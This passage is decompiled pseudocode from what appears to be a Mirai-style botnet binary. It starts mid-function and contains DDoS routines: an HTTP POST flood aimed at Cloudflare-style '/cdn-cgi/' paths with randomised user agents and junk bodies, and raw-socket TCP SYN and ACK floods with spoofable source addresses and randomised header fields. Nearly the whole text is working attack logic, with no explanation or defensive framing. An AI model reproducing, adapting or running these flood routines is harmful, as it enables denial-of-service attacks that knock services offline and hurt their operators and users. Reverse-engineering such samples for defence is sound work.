              pbVar26 = pbVar26 + 1;
              bVar20 = *pbVar26;
              bVar2 = true;
              pbVar25 = local_5160;
            } while (bVar20 != 0);
          }
          local_5154 = pbVar25;
          iVar7 = util_strlen(pbVar24);
          if ((0 < iVar7) && (iVar7 = util_strlen(pbVar24), iVar7 < 0x80)) {
            util_strcpy(iVar5 + 0x100,pbVar24);
          }
LAB_000137a4:
          iVar7 = util_strlen(pbVar24 + (int)(local_5154 + 1));
          if (iVar7 < 0x100) {
            util_zero(iVar5,0xff);
            iVar7 = util_strlen(pbVar24 + (int)(local_5154 + 1));
            if (0 < iVar7) {
              util_strcpy(iVar5,pbVar24 + (int)(local_5154 + 1));
            }
          }
        }
        else if (pbVar25[(int)pbVar26] == 0x2f) goto LAB_000137a4;
        *(undefined4 *)(iVar5 + 0x382) = DAT_0007d174;
        *(undefined1 *)(iVar5 + -0x211) = 10;
        goto LAB_000121c8;
      }
    }
  }
  iVar7 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
  iVar10 = util_strcmp(iVar5 + 0x382,&DAT_0007d1d0);
  if ((iVar10 == 0) && (iVar10 = util_strcmp(iVar5 + 0x382,&DAT_0007d174), iVar10 == 0)) {
    if (iVar7 < sVar16) {
      uVar21 = 10;
    }
    else {
      uVar21 = 1;
    }
  }
  else {
    uVar21 = 7;
  }
  *(undefined1 *)(iVar5 + -0x211) = uVar21;
  __recv_chk(*(undefined4 *)(iVar5 + -0x215),&local_2830,iVar7,0x2801,0x4000);
LAB_000121c8:
  iVar6 = iVar6 + 1;
  iVar5 = iVar5 + 0xc44;
  if ((int)__nmemb <= iVar6) goto LAB_00012014;
  goto LAB_000121e0;
}

// Function: attack_app_cfnull @ 000138dc

void attack_app_cfnull(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  size_t sVar3;
  int iVar4;
  void *pvVar5;
  uint uVar6;
  time_t tVar7;
  size_t sVar8;
  ssize_t sVar9;
  undefined4 uVar10;
  int extraout_r1;
  uint uVar11;
  int iVar12;
  void *pvVar13;
  int iVar14;
  size_t __nmemb;
  undefined4 local_2954;
  int local_2950 [2];
  timeval local_2948;
  sockaddr local_2940;
  fd_set fStack_2930;
  fd_set fStack_28b0;
  uint local_2830;
  undefined4 local_282c;
  undefined1 auStack_2828 [10236];
  int local_2c;
  
  local_2c = *DAT_00014324;
  iVar2 = attack_get_opt_str(param_3,param_4,8,0);
  sVar3 = attack_get_opt_int(param_3,param_4,0x18,1);
  if ((iVar2 == 0) || (iVar4 = util_strlen(iVar2), 0x7f < iVar4)) {
    if (local_2c != *DAT_00014324) {
      __stack_chk_fail();
    }
    return;
  }
  __nmemb = sVar3;
  if (0xff < (int)sVar3) {
    __nmemb = 0x100;
  }
  pvVar5 = calloc(__nmemb,0x29c);
  if (0 < (int)sVar3) {
    iVar12 = 0;
    iVar4 = (int)pvVar5 + 0x214;
    do {
      *(undefined4 *)(iVar4 + -0x214) = 0xffffffff;
      *(undefined1 *)(iVar4 + -0x210) = 0;
      __aeabi_idivmod(iVar12,param_1);
      iVar14 = extraout_r1 * 0x18 + param_2;
      *(undefined4 *)(iVar4 + -0x204) = *(undefined4 *)(iVar14 + 0x10);
      util_strcpy(iVar4,iVar2);
      if (*(byte *)(iVar14 + 0x14) < 0x20) {
        uVar11 = *(uint *)(iVar14 + 0x10);
        uVar6 = rand_next();
        uVar6 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                uVar11 >> 0x18) + (uVar6 >> *(sbyte *)(iVar14 + 0x14));
        *(uint *)(iVar4 + -0x204) =
             uVar6 * 0x1000000 | (uVar6 >> 8 & 0xff) << 0x10 | (uVar6 >> 0x10 & 0xff) << 8 |
             uVar6 >> 0x18;
      }
      uVar6 = rand_next();
      iVar14 = iVar4 + -0x200;
      switch(uVar6 - (((uint)((ulonglong)uVar6 * 0xcccccccd >> 0x20) & 0xfffffffc) + uVar6 / 5)) {
      case 1:
        table_unlock_val(0x30);
        uVar10 = table_retrieve_val(0x30,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x30);
        break;
      case 2:
        table_unlock_val(0x31);
        uVar10 = table_retrieve_val(0x31,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x31);
        break;
      case 3:
        table_unlock_val(0x32);
        uVar10 = table_retrieve_val(0x32,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x32);
        break;
      case 4:
        table_unlock_val(0x33);
        uVar10 = table_retrieve_val(0x33,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x33);
        break;
      default:
        table_unlock_val(0x2f);
        uVar10 = table_retrieve_val(0x2f,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x2f);
      }
      iVar12 = iVar12 + 1;
      iVar4 = iVar4 + 0x29c;
    } while (iVar12 < (int)__nmemb);
  }
  do {
    do {
      do {
        do {
          tVar7 = time((time_t *)0x0);
          memset(&fStack_2930,0,0x80);
          memset(&fStack_28b0,0,0x80);
        } while ((int)sVar3 < 1);
        iVar12 = 0;
        iVar4 = 0;
        iVar2 = (int)pvVar5 + 0x14;
        do {
          cVar1 = *(char *)(iVar2 + -0x10);
          if (cVar1 == '\x01') {
            *(undefined1 *)(iVar2 + -0x10) = 0;
LAB_00013c64:
            local_2940.sa_family = 0;
            local_2940.sa_data[0] = '\0';
            local_2940.sa_data[1] = '\0';
            local_2940.sa_data[2] = '\0';
            local_2940.sa_data[3] = '\0';
            local_2940.sa_data[4] = '\0';
            local_2940.sa_data[5] = '\0';
            local_2940.sa_data[6] = '\0';
            local_2940.sa_data[7] = '\0';
            local_2940.sa_data[8] = '\0';
            local_2940.sa_data[9] = '\0';
            local_2940.sa_data[10] = '\0';
            local_2940.sa_data[0xb] = '\0';
            local_2940.sa_data[0xc] = '\0';
            local_2940.sa_data[0xd] = '\0';
            if (*(int *)(iVar2 + -0x14) != -1) {
              close(*(int *)(iVar2 + -0x14));
            }
            iVar14 = socket(2,1,0);
            *(int *)(iVar2 + -0x14) = iVar14;
            if (iVar14 != -1) {
              uVar6 = fcntl(iVar14,3,0);
              fcntl(iVar14,4,uVar6 | 0x800);
              local_2954 = 0xffff;
              setsockopt(*(int *)(iVar2 + -0x14),0,8,&local_2954,4);
              local_2940.sa_data._2_4_ = *(undefined4 *)(iVar2 + -4);
              local_2940.sa_family = 2;
              local_2940.sa_data[0] = '\0';
              local_2940.sa_data[1] = 'P';
              *(time_t *)(iVar2 + -0xc) = tVar7;
              *(undefined1 *)(iVar2 + -0x10) = 2;
              connect(*(int *)(iVar2 + -0x14),&local_2940,0x10);
switchD_00013b10_caseD_9:
              iVar14 = *(int *)(iVar2 + -0x14);
LAB_00013d1c:
              iVar14 = __fdelt_chk(iVar14);
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_28b0.fds_bits[iVar14] = fStack_28b0.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
            }
          }
          else {
            if (cVar1 == '\0') goto LAB_00013c64;
            switch(cVar1) {
            case '\x02':
              iVar14 = *(int *)(iVar2 + -0x14);
              if (0x1e < (uint)(tVar7 - *(int *)(iVar2 + -0xc))) {
                *(undefined1 *)(iVar2 + -0x10) = 0;
                close(iVar14);
                *(undefined4 *)(iVar2 + -0x14) = 0xffffffff;
                break;
              }
              goto LAB_00013d1c;
            default:
              *(undefined1 *)(iVar2 + -0x10) = 0;
              close(*(int *)(iVar2 + -0x14));
              *(undefined4 *)(iVar2 + -0x14) = 0xffffffff;
              break;
            case '\x05':
              util_zero(&local_282c,0x2800);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,"POST /cdn-cgi/");
              iVar14 = util_strlen(&local_282c);
              rand_alphastr(auStack_2828 + iVar14 + -4,0x10);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4," HTTP/1.1\r\nUser-Agent: ");
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,iVar2);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,"\r\nHost: ");
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,iVar2 + 0x200);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x20);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x20,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x20);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x21);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x21,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x21);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x22);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x22,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x22);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x23);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x23,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x23);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x29);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x29,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x29);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d178);
              table_unlock_val(0x2a);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x2a,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x2a);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              iVar14 = *(int *)(iVar2 + -0x14);
              *(undefined4 *)(iVar2 + 0x284) = 0x5000000;
              sVar8 = util_strlen(&local_282c);
              send(iVar14,&local_282c,sVar8,0x4000);
              *(undefined1 *)(iVar2 + -0x10) = 8;
              *(time_t *)(iVar2 + -8) = tVar7;
              iVar14 = __fdelt_chk(*(undefined4 *)(iVar2 + -0x14));
              fStack_28b0.fds_bits[iVar14] =
                   fStack_28b0.fds_bits[iVar14] | 1 << (*(uint *)(iVar2 + -0x14) & 0x1f);
              iVar14 = __fdelt_chk();
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_2930.fds_bits[iVar14] = fStack_2930.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              break;
            case '\b':
              local_282c = 0;
              memset(auStack_2828,0,0x3fd);
              util_zero(&local_282c,0x401);
              rand_alphastr(&local_282c,0x400);
              uVar6 = *(uint *)(iVar2 + 0x284);
              if ((int)uVar6 < 1) {
                send(*(int *)(iVar2 + -0x14),&DAT_0007d1e8,3,0x4000);
                uVar6 = *(uint *)(iVar2 + -0x14);
              }
              else {
                if ((int)uVar6 < 0x400) {
                  auStack_2828[uVar6 - 4] = 0;
                }
                else if ((uVar6 & 0x3ff) == 0) {
                  local_2830 = uVar6 & 0x3ff;
                  util_zero(&local_2830,4);
                  util_itoa(0x400,0x10,&local_2830);
                  iVar14 = *(int *)(iVar2 + -0x14);
                  sVar8 = util_strlen(&local_2830);
                  send(iVar14,&local_2830,sVar8,0x4000);
                  send(*(int *)(iVar2 + -0x14),&DAT_0007d1a0,2,0x4000);
                }
                iVar14 = *(int *)(iVar2 + -0x14);
                sVar8 = util_strlen(&local_282c);
                sVar9 = send(iVar14,&local_282c,sVar8,0x4000);
                if (sVar9 == -1) {
                  *(undefined1 *)(iVar2 + -0x10) = 1;
                  break;
                }
                iVar14 = util_strlen(&local_282c);
                if (iVar14 != sVar9) {
                  *(undefined1 *)(iVar2 + -0x10) = 9;
                }
                *(int *)(iVar2 + 0x284) = *(int *)(iVar2 + 0x284) - sVar9;
                iVar14 = __fdelt_chk(*(undefined4 *)(iVar2 + -0x14));
                uVar6 = *(uint *)(iVar2 + -0x14);
                fStack_28b0.fds_bits[iVar14] = fStack_28b0.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              }
              *(time_t *)(iVar2 + -8) = tVar7;
              iVar14 = __fdelt_chk(uVar6);
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_2930.fds_bits[iVar14] = fStack_2930.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              break;
            case '\t':
              goto switchD_00013b10_caseD_9;
            }
          }
          iVar4 = iVar4 + 1;
          iVar2 = iVar2 + 0x29c;
        } while (iVar4 < (int)__nmemb);
      } while (iVar12 == 0);
      local_2948.tv_usec = 0;
      local_2948.tv_sec = 1;
      iVar2 = select(iVar12,&fStack_2930,&fStack_28b0,(fd_set *)0x0,&local_2948);
      time((time_t *)0x0);
    } while (iVar2 < 1);
    iVar4 = 0;
    iVar2 = (int)pvVar5 + 4;
    pvVar13 = pvVar5;
    do {
      if (*(int *)(iVar2 + -4) != -1) {
        iVar12 = __fdelt_chk();
        uVar6 = *(uint *)(iVar2 + -4);
        if ((fStack_28b0.fds_bits[iVar12] & 1 << (uVar6 & 0x1f)) != 0) {
          if (*(char *)((int)pvVar13 + 4) == '\x02') {
            local_2950[0] = 0;
            local_2950[1] = 4;
            iVar12 = getsockopt(uVar6,1,4,local_2950,(socklen_t *)(local_2950 + 1));
            if (iVar12 != 0 || local_2950[0] != 0) {
              close(*(int *)(iVar2 + -4));
              *(undefined4 *)(iVar2 + -4) = 0xffffffff;
              *(undefined1 *)((int)pvVar13 + 4) = 0;
              goto LAB_00013bdc;
            }
            *(undefined1 *)((int)pvVar13 + 4) = 4;
            uVar6 = *(uint *)(iVar2 + -4);
          }
          else if (*(char *)((int)pvVar13 + 4) == '\t') {
            *(undefined1 *)((int)pvVar13 + 4) = 8;
          }
        }
        iVar12 = __fdelt_chk(uVar6);
        if ((fStack_2930.fds_bits[iVar12] & 1 << (*(uint *)(iVar2 + -4) & 0x1f)) != 0) {
          *(undefined1 *)((int)pvVar13 + 4) = 1;
        }
      }
LAB_00013bdc:
      iVar4 = iVar4 + 1;
      pvVar13 = (void *)((int)pvVar13 + 0x29c);
      iVar2 = iVar2 + 0x29c;
    } while (iVar4 < (int)__nmemb);
  } while( true );
}

// Function: attack_tcp_syn @ 00014328

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  undefined1 *puVar19;
  uint uVar20;
  undefined4 uVar21;
  sockaddr *__addr;
  uint uVar22;
  void *__buf;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000148f0;
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar18 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_30;
          puVar19 = (undefined1 *)calloc(0x80,1);
          *puVar19 = 0x45;
          *(undefined2 *)(puVar19 + 2) = 0x3c00;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar19 + 6) = 0x40;
          }
          *(undefined1 **)((int)pvVar14 + iVar18 * 4) = puVar19;
          puVar19[1] = uVar1;
          *(ushort *)(puVar19 + 4) = uVar4 << 8 | uVar4 >> 8;
          puVar19[8] = uVar2;
          uVar21 = *(undefined4 *)(iVar18 * 0x18 + param_2 + 0x10);
          *(int *)(puVar19 + 0xc) = iVar17;
          *(ushort *)(puVar19 + 0x14) = uVar5 << 8 | uVar5 >> 8;
          *(undefined4 *)(puVar19 + 0x10) = uVar21;
          *(uint *)(puVar19 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
          *(ushort *)(puVar19 + 0x16) = uVar6 << 8 | uVar6 >> 8;
          *(ushort *)(puVar19 + 0x20) =
               (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 |
               (uVar9 & 1) << 0xb | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
               *(ushort *)(puVar19 + 0x20) & 0xc00f;
          puVar19[9] = 6;
          *(undefined2 *)(puVar19 + 0x28) = 0x402;
          uVar20 = rand_next();
          *(undefined4 *)(puVar19 + 0x2c) = 0xa080204;
          uVar20 = (uVar20 & 0xf) + 0x578;
          *(ushort *)(puVar19 + 0x2a) = (ushort)((uVar20 & 0xff) << 8) | (ushort)(uVar20 >> 8);
          uVar21 = rand_next();
          *(undefined4 *)(puVar19 + 0x30) = uVar21;
          local_30 = local_30 + 1;
          *(undefined4 *)(puVar19 + 0x38) = 0x6030301;
          *(undefined4 *)(puVar19 + 0x34) = 0;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar18 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar14 + local_30 * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            uVar22 = *(uint *)(iVar18 + 0x10);
            uVar20 = rand_next();
            uVar20 = (uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8 |
                     uVar22 >> 0x18) + (uVar20 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar20 * 0x1000000 | (uVar20 >> 8 & 0xff) << 0x10 | (uVar20 >> 0x10 & 0xff) << 8 |
                 uVar20 >> 0x18;
          }
          if (iVar17 == -1) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar21;
          }
          if (uVar4 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar21;
          }
          if (iVar16 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar21;
          }
          if ((uVar7 & 0xff) != 0) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar13;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c != *DAT_000148f0) {
    __stack_chk_fail();
  }
  return;
}

// Function: attack_tcp_ack @ 000148f4

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  char cVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  undefined4 uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  sockaddr *__addr;
  uint uVar29;
  void *__buf;
  uint uVar30;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000151f4;
  pvVar7 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar12 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar16 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar17 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0x10,0);
  uVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar20 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar20 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        uVar13 = uVar13 & 1;
        uVar14 = uVar14 & 1;
        uVar16 = uVar16 & 1;
        uVar17 = uVar17 & 1;
        uVar23 = (uVar18 & 0xffff) + 0x28;
        uVar24 = (uVar23 & 0xff) << 8 | uVar23 >> 8 & 0xff;
        uVar25 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar26 = (uVar8 & 0xff) << 8 | (uVar8 & 0xffff) >> 8;
        uVar27 = (uVar10 & 0xff) << 8 | (uVar10 & 0xffff) >> 8;
        uVar30 = uVar24 | uVar26 << 0x10;
        uVar28 = (uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff;
        uVar29 = uVar25 | uVar27 << 0x10;
        uVar23 = uVar15 & 1;
        if (cVar3 == '\0') {
          if ((uVar15 & 0xff) == 0) {
            do {
              iVar20 = local_30;
              puVar21 = (undefined1 *)calloc(0x5e6,1);
              *puVar21 = 0x45;
              *(uint *)(puVar21 + 0x14) = uVar29;
              *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
              puVar21[1] = uVar1;
              *(uint *)(puVar21 + 2) = uVar30;
              puVar21[8] = uVar2;
              *(int *)(puVar21 + 0xc) = iVar19;
              *(uint *)(puVar21 + 0x18) = uVar28;
              puVar21[0x21] =
                   puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                   (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
              *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
              puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
              puVar21[9] = 6;
              uVar6 = rand_next();
              *(undefined2 *)(puVar21 + 0x22) = uVar6;
              rand_str(puVar21 + 0x28,uVar18);
              local_30 = local_30 + 1;
            } while (local_30 < (int)param_1);
          }
          else {
            do {
              iVar20 = local_30;
              puVar21 = (undefined1 *)calloc(0x5e6,1);
              *puVar21 = 0x45;
              *(uint *)(puVar21 + 0x14) = uVar29;
              *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
              puVar21[1] = uVar1;
              *(uint *)(puVar21 + 2) = uVar30;
              puVar21[8] = uVar2;
              *(int *)(puVar21 + 0xc) = iVar19;
              *(uint *)(puVar21 + 0x18) = uVar28;
              puVar21[0x21] =
                   puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                   (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
              *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
              puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
              puVar21[9] = 6;
              uVar6 = rand_next();
              *(undefined2 *)(puVar21 + 0x22) = uVar6;
              puVar21[0x21] = puVar21[0x21] | 8;
              rand_str(puVar21 + 0x28,uVar18);
              local_30 = local_30 + 1;
            } while (local_30 < (int)param_1);
          }
        }
        else if ((uVar15 & 0xff) == 0) {
          do {
            iVar20 = local_30;
            puVar21 = (undefined1 *)calloc(0x5e6,1);
            *puVar21 = 0x45;
            *(uint *)(puVar21 + 0x14) = uVar29;
            *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
            puVar21[1] = uVar1;
            *(uint *)(puVar21 + 2) = uVar30;
            puVar21[8] = uVar2;
            *(int *)(puVar21 + 0xc) = iVar19;
            *(uint *)(puVar21 + 0x18) = uVar28;
            puVar21[0x21] =
                 puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                 (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
            *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
            puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
            *(undefined2 *)(puVar21 + 6) = 0x40;
            puVar21[9] = 6;
            uVar6 = rand_next();
            *(undefined2 *)(puVar21 + 0x22) = uVar6;
            rand_str(puVar21 + 0x28,uVar18);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        }
        else {
          do {
            iVar20 = local_30;
            puVar21 = (undefined1 *)calloc(0x5e6,1);
            *(short *)(puVar21 + 4) = (short)uVar26;
            *(short *)(puVar21 + 0x14) = (short)uVar25;
            *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
            *puVar21 = 0x45;
            puVar21[1] = uVar1;
            *(short *)(puVar21 + 2) = (short)uVar24;
            puVar21[8] = uVar2;
            *(int *)(puVar21 + 0xc) = iVar19;
            *(uint *)(puVar21 + 0x18) = uVar28;
            *(short *)(puVar21 + 0x16) = (short)uVar27;
            puVar21[0x21] =
                 puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                 (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
            *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
            puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
            *(undefined2 *)(puVar21 + 6) = 0x40;
            puVar21[9] = 6;
            uVar6 = rand_next();
            *(undefined2 *)(puVar21 + 0x22) = uVar6;
            puVar21[0x21] = puVar21[0x21] | 8;
            rand_str(puVar21 + 0x28,uVar18);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        }
      }
      uVar13 = (uVar18 & 0xffff) + 0x14;
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar20 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar7 + local_30 * 4);
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            uVar15 = *(uint *)(iVar20 + 0x10);
            uVar14 = rand_next();
            uVar14 = (uVar15 << 0x18 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                     uVar15 >> 0x18) + (uVar14 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar14 * 0x1000000 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                 uVar14 >> 0x18;
          }
